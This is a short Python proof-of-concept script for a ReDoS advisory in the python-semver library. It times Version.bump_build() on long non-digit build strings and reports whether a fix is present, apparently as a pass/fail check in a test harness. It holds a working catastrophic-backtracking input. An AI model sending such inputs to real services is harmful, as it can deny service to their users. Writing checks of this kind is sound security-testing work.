"""Reference proof of concept for GHSA-3qgw-g8j9-rcg4 (python-semver ReDoS).

Exits 0 if Version.bump_build() on an attacker-controlled build string shows
super-quadratic time (the catastrophic _LAST_NUMBER regex); exits 1 if the
input is rejected or scales linearly (the fix). Run from the repo root.
"""
import os
import sys
import time

sys.path.insert(0, os.path.join(os.getcwd(), "src"))
import semver  # noqa: E402


def t(n):
    # A long run of non-digits is the worst case for r"(?:[^\d]*(\d+)[^\d]*)+".
    try:
        v = semver.Version(1, 2, 3, build="a" * n)
    except Exception as e:  # the fix caps length and rejects before parsing
        return None, f"rejected at construction: {e!r}"
    s = time.perf_counter()
    try:
        v.bump_build()
    except Exception as e:
        return None, f"rejected at bump_build: {e!r}"
    return time.perf_counter() - s, None


small, err_s = t(4000)
big, err_b = t(16000)
for n, (el, er) in (("4000", (small, err_s)), ("16000", (big, err_b))):
    print(f"n={n}: " + (er if er else f"{el:.3f}s"))

if small is None or big is None:
    print("NOT vulnerable: oversized build strings are rejected.")
    sys.exit(1)

ratio = big / small if small > 0 else float("inf")
# 4x the input; linear would be ~4x, quadratic ~16x. Also require it to be slow.
print(f"scaling (16000/4000) = {ratio:.1f}x; big took {big:.3f}s")
if ratio >= 8 and big >= 1.0:
    print("VULNERABLE: super-quadratic ReDoS in _increment_string via bump_build.")
    sys.exit(0)
print("NOT vulnerable: no super-linear blow-up.")
sys.exit(1)
